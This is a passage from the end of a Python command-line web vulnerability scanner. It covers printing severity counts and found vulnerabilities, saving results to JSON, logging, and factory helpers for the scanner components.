        severity_counts = result.statistics.get("severity_counts", {})
        for severity, count in severity_counts.items():
            if count > 0:
                print(f"{severity.upper():<10}: {count}")
                logger.log_info(f"{severity}: {count} vulnerabilities")
        
        if result.vulnerabilities:
            print("\n🔍 FOUND VULNERABILITIES:")
            print("-" * 40)
            for i, vuln in enumerate(result.vulnerabilities[:10], 1):
                print(f"\n{i}. {vuln['type'].upper()} ({vuln['severity']})")
                print(f"   URL: {vuln['url'][:80]}")
                print(f"   Description: {vuln['description']}")
                logger.log_warning(f"Vulnerability found: {vuln['type']} at {vuln['url']}")
        
        if args.output:
            with open(args.output, 'w') as f:
                json.dump(result.to_dict(), f, indent=2)
            print(f"\n💾 Results saved to: {args.output}")
            logger.log_info(f"Results saved to {args.output}")
    
    elif result.status == ScanStatus.FAILED:
        error_msg = f"Scan failed: {result.statistics.get('error', 'Unknown error')}"
        print(f"\n❌ {error_msg}")
        logger.log_error(error_msg)
    
    logger.log_info("CLI scanner finished")


# ==================== INTEGRATION HELPERS ====================
def get_scanner_components():
    """Return all scanner components for integration"""
    return {
        "URLValidator": URLValidator,
        "WebCrawler": WebCrawler,
        "VulnerabilityScanner": VulnerabilityScanner,
        "ScannerEngine": ScannerEngine,
        "Severity": Severity,
        "ScanStatus": ScanStatus,
        "ScanResult": ScanResult
    }


def create_scanner(target_url: str, **kwargs) -> ScannerEngine:
    """Factory function to create scanner instance"""
    return ScannerEngine(target_url, **kwargs)


# ==================== MAIN EXECUTION ====================
if __name__ == "__main__":
    run_cli_scan()